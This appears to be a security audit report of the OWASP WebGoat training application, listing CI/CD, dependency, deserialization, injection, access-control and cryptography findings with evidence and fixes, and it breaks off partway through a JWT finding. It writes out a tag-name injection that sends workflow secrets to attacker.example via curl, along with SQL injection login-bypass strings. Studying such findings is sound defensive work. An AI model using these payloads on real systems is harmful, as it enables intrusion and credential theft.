
## .github/workflows/build.yml

### [MEDIUM] CI/CD supply-chain risk: third-party Actions pinned to mutable tags instead of immutable commit SHAs
- **File**: `.github/workflows/build.yml:19-31,41`
- **CWE**: CWE-829
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
...
-   uses: actions/checkout@v7
```
- **Explanation**: All GitHub Actions are referenced by mutable version tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than full-length commit SHAs. If any of these repositories (notably the third-party `pre-commit/action` and `pre-commit-ci/lite-action`) is compromised or a tag is forcibly moved, attacker-controlled code would automatically execute in this workflow on every build. Because the workflow triggers on `pull_request` for untrusted PR code, a compromised action runs with access to the repository checkout and any future secrets added to this workflow. Pinning to immutable SHAs (with the version as a comment) eliminates this vector. This is a concrete CI/CD hardening weakness per GitHub's security-hardening guidance for third-party actions.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
```
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow triggers on any tag matching `v*`. GitHub expression interpolation (`${{ github.ref_name }}`) performs literal text substitution into the shell script, so a tag name containing shell metacharacters becomes executed code. Git ref names may contain `;`, `$(`, backticks, `|`, etc. (spaces can be replaced with `${IFS}`), so a tag such as `v$(curl${IFS}attacker.example/?d=$(base64<w<$GITHUB_ENV))` pushed by anyone with tag-push permission (a collaborator, a compromised token, or via permissive branch/tag rules) executes arbitrary commands in the runner. The injected command runs in the `release` job, which holds the `contents: write` token and has access to `secrets.DOCKERHUB_TOKEN` (used at lines 57–58), allowing exfiltration of the Docker Hub credential and forging of releases/images. The correct fix is to pass the value through `env:` and quote it (`env: TAG: ${{ github.ref_name }}`, then `"$TAG"`), never interpolate expressions into `run:` scripts.

### [MEDIUM] Third-party actions pinned to mutable tags with an elevated `GITHUB_TOKEN`
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-494
- **Evidence**:
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
```
```
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow consumes third-party actions (`devops-infra/action-commit-push`, `devops-infra/action-pull-request`, and the `docker/*` and `softprops/*` actions) pinned to mutable tags rather than immutable commit SHAs. If any of these upstream repositories (or a maintainer account) is compromised, the attacker-controlled action version executes in this workflow with a `GITHUB_TOKEN` granted `contents: write` and `pull-requests: write` (lines 90–92), enabling arbitrary commits/PRs to the repository and tampering with releases. Because this pipeline runs on every release tag, a single poisoned action version gives persistent supply-chain control over the WebGoat codebase. Pin all third-party actions to a full 40-character commit SHA (`uses: devops-infra/action-commit-push@<sha>`), which also applies to `softprops/action-gh-release@v3` (line 37) and the `docker/*` actions (lines 47, 52, 55, 61, 74).

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (known RCE deserialization CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
  112      <xstream.version>1.4.5</xstream.version>
...
  146        <dependency>
  147          <groupId>com.thoughtworks.xstream</groupId>
  148          <artifactId>xstream</artifactId>
  149          <version>${xstream.version}</version>
  150        </dependency>
...
  333      <dependency>
  334        <groupId>com.thoughtworks.xstream</groupId>
  335        <artifactId>xstream</artifactId>
  336      </dependency>
```
- **Explanation**: XStream 1.4.5 (released ~2014) is affected by dozens of published CVEs rated Critical/High, including CVE-2021-21344, CVE-2021-21345, CVE-2021-21346, CVE-2021-29505 and CVE-2020-26258/26259, which allow remote code execution, SSRF, or file deletion when XStream deserializes attacker-controlled XML. The security hardening that blacklists dangerous types by default was only introduced in 1.4.18; on 1.4.5 a security framework is not enabled by default, so any code path that feeds user-supplied XML to `xstream.fromXML()` yields direct RCE. XStream is a non-test runtime dependency of the application. Note: this appears deliberate for the vulnerable-components lesson ("do not update necessary for lesson"), but if this artifact is deployed anywhere beyond an isolated training lab, the vulnerable library ships in the final jar.

### [MEDIUM] Vulnerable dependency: Apache Commons Collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
   71      <commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons Collections 3.2.1 contains the infamous `InvokerTransformer`/`Transformer` gadget chains (CVE-2015-6420 / CVE-2015-7501) that enable remote code execution when an application deserializes attacker-controlled Java object streams. The version is pinned to a vulnerable release explicitly so the gadget remains available for the vulnerable-components lesson. Any code in the built application that performs `ObjectInputStream.readObject()` on untrusted input (or exposes this library alongside another vulnerable deserialization sink) becomes exploitable to pre-auth RCE. It should be isolated to the lesson module and never present in a production build.

### [LOW] OWASP dependency-check runs only in an opt-in Maven profile
- **File**: `pom.xml:832`
- **CWE**: CWE-1357 (Reliance on Source Code-Related Security Assumptions) / insecure CI/CD configuration
- **Evidence**:
```
  832      <profile>
  833        <id>owasp</id>
  834        <activation>
  835          <activeByDefault>false</activeByDefault>
  836        </activation>
  837        <build>
  838          <plugins>
  839            <plugin>
  840              <groupId>org.owasp</groupId>
  841              <artifactId>dependency-check-maven</artifactId>
...
  843                <failBuildOnCVSS>7</failBuildOnCVSS>
```
- **Explanation**: The only SCA gate (`dependency-check-maven` with `failBuildOnCVSS=7`) is disabled by default and only runs when the `owasp` profile is explicitly activated (`mvn ... -Powasp`). In a default `mvn install`/CI pipeline, known-vulnerable dependencies (e.g., the XStream 1.4.5 and Commons Collections 3.2.1 pins above) are never flagged and never fail the build. This is consistent with the project's deliberately-insecure nature, but in any fork or deployment where the CI does not invoke the `owasp` profile, vulnerable components reach the artifact undetected.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization leading to Arbitrary Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
  46    private void readObject(ObjectInputStream stream) throws Exception {
  47      // unserialize data so taskName and taskAction are available
  48      stream.defaultReadObject();
...
  63      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
  64          && taskAction.length() < 22) {
  65        log.info("about to execute: {}", taskAction);
  66        try {
  67          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs attacker-controlled work inside `readObject()`. Any code path that deserializes a `VulnerableTaskHolder` from untrusted data (e.g., a serialized object received over the network, from a cookie/session, or from user-supplied input) triggers `Runtime.getRuntime().exec(taskAction)` with the attacker-controlled `taskAction` string, resulting in remote code execution.

An attacker crafts a serialized `VulnerableTaskHolder` with `requestedExecutionTime` set within the allowed 10-minute window (bypassing the "outdated" check at lines 54-60) and a `taskAction` string that passes the naive allowlist: it must start with `sleep` or `ping` and be shorter than 22 characters. This still permits execution of attacker-chosen commands — e.g., `sleep <attacker-host>` could be abused, and more importantly the guard is trivially bypassable in general (e.g., command injection via the arguments of `ping`/`sleep` such as `ping -f payload` style tricks, or on systems where these commands accept extra arguments that spawn processes). Even within the strict constraint, executing an OS command from deserialized data is a classic gadget: the deserialization endpoint becomes an RCE sink, and the object also serves as a gadget in broader deserialization chains (any endpoint that deserializes attacker data can invoke this class's `readObject` to execute commands).

Impact: full remote code execution with the privileges of the application server. The time-window check and command prefix allowlist are insufficient mitigations — security checks must never be embedded in `readObject` logic, and deserialization of untrusted data should be replaced with a safe format (e.g., JSON) or object-level filtering (ObjectInputFilter allowlisting) applied before any class's `readObject` runs.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 (Weak Encoding for Password Using 'Disabled' Character Encoding) / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are stored in the user store in cleartext and compared verbatim. Anyone who gains read access to the database (SQL injection elsewhere, backups, logs, dumps) obtains every user's password directly, which is especially damaging if credentials are reused on other systems. Modern Spring Security deprecates and warns against this encoder; a `DelegatingPasswordEncoder` with bcrypt/argon2 should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled for the entire application, any state-changing request (password change, lesson submission, admin actions under `/service/admin/**`, registration, etc.) can be forged by a malicious third-party page while the victim's session cookie is attached automatically by the browser. Because authentication is session-based (`JSESSIONID` with form login), an attacker can craft a cross-site POST that performs privileged actions as the logged-in victim.

### [MEDIUM] Unauthenticated access to all Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
.requestMatchers(
        "/favicon.ico",
        "/css/**",
        ...
        "/actuator/**")
    .permitAll()
```
- **Explanation**: The wildcard `permitAll()` on `/actuator/**` exposes Spring Boot Actuator endpoints without authentication. Depending on which endpoints are enabled, this leaks sensitive information (`/actuator/env`, `/actuator/configprops`, `/actuator/heapdump` — which can contain secrets, session IDs, and in-memory credentials) and in some configurations allows modification of logging levels or even triggering shutdowns. Actuator endpoints should be authenticated and restricted to administrative users.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all of Spring Security's default protective response headers, including `X-Content-Type-Options: nosniff`, the `X-XSS-Protection`/CSP headers, cache-control on authenticated responses, and — critically for a session-based app — the `Strict-Transport-Security` and referrer policies. This weakens defenses-in-depth against content sniffing, cached authenticated pages leaking via shared caches, and clickjacking (`X-Frame-Options` is also removed), amplifying the impact of the already-disabled CSRF protection.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: global deletion of all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete endpoint is not scoped to the caller. Unlike the `GET` handlers, it never consults the `Authentication` object and invokes `mailboxRepository.deleteAll()`, which removes every email of **every** user in the database. Any user (or any session permitted to reach `/mail`) can issue a single `DELETE /mail` request to wipe all other users' mailboxes. This is a denial-of-service and data-integrity issue: emails used by lessons (e.g. verification/reset mails) can be destroyed for all users, breaking session-bound workflows. The correct behavior is to delete only the emails belonging to the authenticated user (e.g. `mailboxRepository.deleteByRecipient(username)`).

### [MEDIUM] Missing authorization on mail submission allows arbitrary sender/recipient spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-640 (Weak Password Recovery Mechanism for Forgotten Password — enabler)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint takes the entire `Email` object from the request body and persists it verbatim, with no validation of or restriction on the `sender`, `recipient`, or `contents` fields, and no check tying the message to the authenticated user or to a specific lesson. Any user who can reach `/mail` can craft a POST with an arbitrary `recipient` and an arbitrary `sender` (e.g. `admin@webgoat.local` or a support address), delivering a fully attacker-controlled, spoofed message into another user's mailbox. Because mail in this application is used for account-verification/password-reset style workflows, an attacker can inject a link (e.g. a password-reset URL pointing to their own host) into a victim's mailbox and phish them from within the trusted application, or poison other users' lesson state. The recipient (and ideally the sender) should be derived server-side from the authenticated user, not from the request body.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username, which is attacker-controlled at registration time via `addUser(username, password)`, is concatenated directly into a DDL statement executed by `JdbcTemplate`. A username containing a double quote or semicolon allows the attacker to break out of the quoted identifier and inject arbitrary SQL (e.g., a username like `foo" ; <arbitrary statement> --`), executing it with the privileges of the application's DB connection, which also has `dba` authorization rights. Since this runs in the per-user schema-creation flow, the impact ranges from tampering with application data to full database compromise depending on the underlying HSQLDB/DBMS capabilities. The username should be validated against a strict allowlist (alphanumerics) before being used in any DDL.

### [MEDIUM] Passwords stored and processed in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
```
```java
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The code explicitly documents that the new password is persisted as-is because the application configures Spring Security's `NoOpPasswordEncoder`. Passwords are therefore stored in the database in clear text (no hashing/salting). Any database compromise, SQL injection elsewhere in the application (see the injection above, which compounds this issue), backup leak, or log/debug exposure directly reveals user credentials. Passwords must be hashed with an adaptive salted algorithm such as BCrypt, Argon2, or PBKDF2.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security verification bypass by omitting required security question parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The verification logic only validates an answer **if the corresponding key is present** in the submitted map. An attacker who submits two parameters with different names — e.g., `secQuestion2=x&secQuestion3=y` — satisfies the size check on line 59 (`entrySet().size() == 2`), while both `containsKey("secQuestion0")` and `containsKey("secQuestion1")` evaluate to `false`. Both validation checks are short-circuited and the method returns `true` without any correct answer ever being supplied. This allows an attacker to fully bypass the security-question challenge and take over or access the account (account takeover / broken authentication), knowing nothing about the victim. The `userId` parameter is also never used to look up per-user questions, so the check is not bound to the account being verified, compounding the flaw.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query despite PreparedStatement usage
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The query is built by string concatenation and passed to `prepareStatement()`, which does not parameterize anything — using `PreparedStatement` without bind parameters (`?`) provides no protection. `username_login` is constrained to the literal `"Larry"` by the check on line 39, but `password_login` is fully attacker-controlled and is concatenated directly into the SQL. An attacker can submit `username_login=Larry` and `password_login=' OR '1'='1` (or `x' OR 1=1 --`), producing the query `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`, which always matches. The result set is non-empty, so the endpoint returns the challenge flag via `flags.getFlag(5)` on line 53, allowing authentication bypass. Depending on the underlying database and driver, stacked or UNION-based injections could enable further data exfiltration from the database. The fix is to use a true parameterized query with `?` placeholders and `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation with weak public exponent (e=3) enables signature forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
...
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The signing keys are randomly generated with public exponents as small as 3, 5, 17, or 257. `signMessage()` acts as a signing oracle over attacker-controlled input (the message is caller/user supplied, and `verifyAssignment()` checks a user-supplied `modulus` string against the signature). With e=3 (and to a lesser extent the other tiny exponents), a Bleichenbacher-style low-exponent signature forgery becomes feasible: an attacker crafts the message (the hex modulus they submit, which they fully control) so that the PKCS#1 v1.5-encoded value is a perfect cube/small power over the real modulus, producing a valid signature without ever knowing the private key. The forged signature then passes `verifyMessage()`/`verifyAssignment()`, defeating the signature-based check. Standard practice is to fix e = 65537 (the commented-out `keyPairGenerator.initialize(2048)` on line 44 did this correctly); selecting e randomly from tiny Fermat primes is a concrete crypto misuse that weakens all signatures produced by this utility.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of weak MD5 hash algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is a cryptographically broken hash function (fast, unsalted, collision-prone). It must never be used to protect credentials or any security-sensitive value. An attacker who obtains such a hash can crack it rapidly (rainbow tables / brute force) and recover the original secret. (Note: in this file it is used deliberately as the subject of the lesson, but the pattern itself is the flagged weakness.)

### [LOW] Insecure random number generator (java.util.Random) for security-relevant value selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
(and identically at line 55 for the SHA-256 challenge)
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small number of observed outputs. Whenever a random value is used in a security context (challenge/secret generation, tokens, nonces), `java.security.SecureRandom` must be used instead. Here the predictability further weakens an already weak secret-selection scheme, allowing an attacker to predict which "secret" was chosen.

### [LOW] Hardcoded credentials/secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The "secrets" used by the hashing challenges are hardcoded dictionary passwords that ship with the source (and the compiled artifact). Anyone with access to the binary can enumerate them offline, and the tiny keyspace (5 entries) means the challenge is trivially solvable without any cryptanalysis. Secrets used for authentication or verification should never be embedded in source code.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Sensitive private key material exposed via GET endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / related to CWE-316 (Cleartext Storage of Sensitive Information in memory/session)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The endpoint generates an RSA key pair server-side and returns the full PEM-encoded private key in an HTTP response body via a `GET`-mapped route (`@RequestMapping` without method restriction also accepts any HTTP verb). Private key material disclosed over a GET request is subject to browser/proxy caching, may end up in access logs or HTTP interception points, and violates the fundamental rule that private keys should never leave the server-side trust boundary. Any compromise of the client session (XSS elsewhere in the application, shared machine, session hijacking) directly yields the private key, since the same key pair is reused for the subsequent signature verification at `/crypto/signing/verify` (line 59-70). If this key pair were ever reused for anything beyond the lesson (e.g., signing tokens or data), disclosure of the private key would allow an attacker to forge signatures and impersonate the key holder — the exact "signature forgery" scenario the verify endpoint is meant to guard against. Additionally, the private key is persisted in plaintext in the HTTP session object (`setAttribute("privateKeyString", privateKey)`), extending its exposure window for the life of the session.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure deserialization of user-controlled data (Java native deserialization)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is fully attacker-controlled and passed directly to `ObjectInputStream.readObject()`. The type check (`instanceof VulnerableTaskHolder`) occurs **after** deserialization has already executed, so it provides no protection: all code executed during `readObject()` (readObject overrides on the deserialized class and any gadget classes reachable from the deserialization stream) runs before the check. An attacker can supply a Base64-encoded serialized object that triggers the `VulnerableTaskHolder` `readObject()` logic — which executes its `task` field as an OS command via `Runtime.exec` — or any other gadget chain on the classpath, achieving arbitrary remote command execution (RCE) on the server. The post-hoc `instanceof` check, the `String` special-case, and the timing-based delay checks do not mitigate the deserialization itself; they only gate which lesson feedback is returned.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, sequentially generated session IDs
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-344 (Use of Invariant Value in a Security Context) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are not random — they are a monotonically incrementing counter (`++id`) seeded once with `new Random().nextLong()`, concatenated with the current epoch millisecond. An attacker who observes one legitimate session ID (e.g., their own, issued after login) learns the exact counter value and can trivially predict other users' session IDs by incrementing the counter and adjusting the timestamp. Since the server keeps the last 50 IDs in a queue (line 24-26, `MAX_SESSIONS = 50`), an attacker needs only a handful of guesses to hit a live session, enabling full session hijacking (account takeover). Cryptographically random IDs (e.g., `SecureRandom`/`UUID`) are required for session tokens.

### [HIGH] Automatic authentication of unauthenticated sessions (broken authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:50-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
  authorizedUserAutoLogin();

  return authentication;
}

protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: When a request presents an unknown or empty session ID, `authenticate()` calls `authorizedUserAutoLogin()`, which — roughly 25% of the time (when the random double is ≥ 0.75) — issues a brand-new session, marks it `setAuthenticated(true)`, and stores it as a valid session. An unauthenticated attacker therefore gains an authenticated session simply by retrying with an empty/invalid session cookie until the coin flip succeeds (guaranteed within a few requests). This completely bypasses the authentication control; any endpoint guarded by this provider is accessible without valid credentials.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing authorization on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path variable and a fully attacker-controlled `UserProfile` body (including `role` and `color`), but never verifies that `userId` matches the authenticated user (`authUserId`). The authenticated user ID is read but only used to decide which success/failure message to return — the profile update is performed and persisted regardless. Any authenticated user can therefore modify another user's profile (e.g., changing another user's role) simply by putting a different user's ID in the URL, resulting in broken access control / IDOR. Even the in-code comments acknowledge that no proper authorization check is performed. The correct fix would be to reject any request where `userId` does not match the authenticated session user (or enforce a server-side role-based authorization check) before mutating the profile.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference / Broken Access Control on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The `userId` path variable is fully attacker-controlled and used to construct a `UserProfile` that is returned to the caller. The endpoint performs no horizontal authorization check — it only verifies that the requested ID differs from the current session user's ID (`!userId.equals(authUserId)`), meaning any authenticated user can request any other user's profile by iterating over identifiers. The code even acknowledges the missing check in the comment ("secure code would ensure there was a horizontal access control check"). An attacker who is authenticated as `tom` (session value `idor-authenticated-as`) can retrieve the profile of user `2342388` (including whatever data `profileToMap()` exposes, e.g., personal data, email, salary details), resulting in unauthorized disclosure of another user's information.

Note: this appears to be an intentionally vulnerable lesson in OWASP WebGoat. If this code is intended for production use, it constitutes a genuine broken access control flaw and must enforce object-level authorization (verify the requesting user is permitted to access the requested profile).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and account credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC secret used to sign and verify all JWTs (lines 73, 91, 121) is hardcoded in source. Anyone with access to the source (or the compiled artifact) can forge arbitrary tokens, e.g. a token with `"user": "Tom"` and `"admin": "true"`, and pass the signature check in both `checkout` and `newToken`, fully impersonating any user. The hardcoded login password also lets anyone authenticate as Jerry at `/JWT/refresh/login` to obtain a valid token/refresh-token pair as a starting point.

### [MEDIUM] Expired JWTs are accepted when refreshing tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```java
    } catch (ExpiredJwtException e) {
      user = (String) e.getClaims().get("user");
      refreshToken = (String) json.get("refresh_token");
    }
```
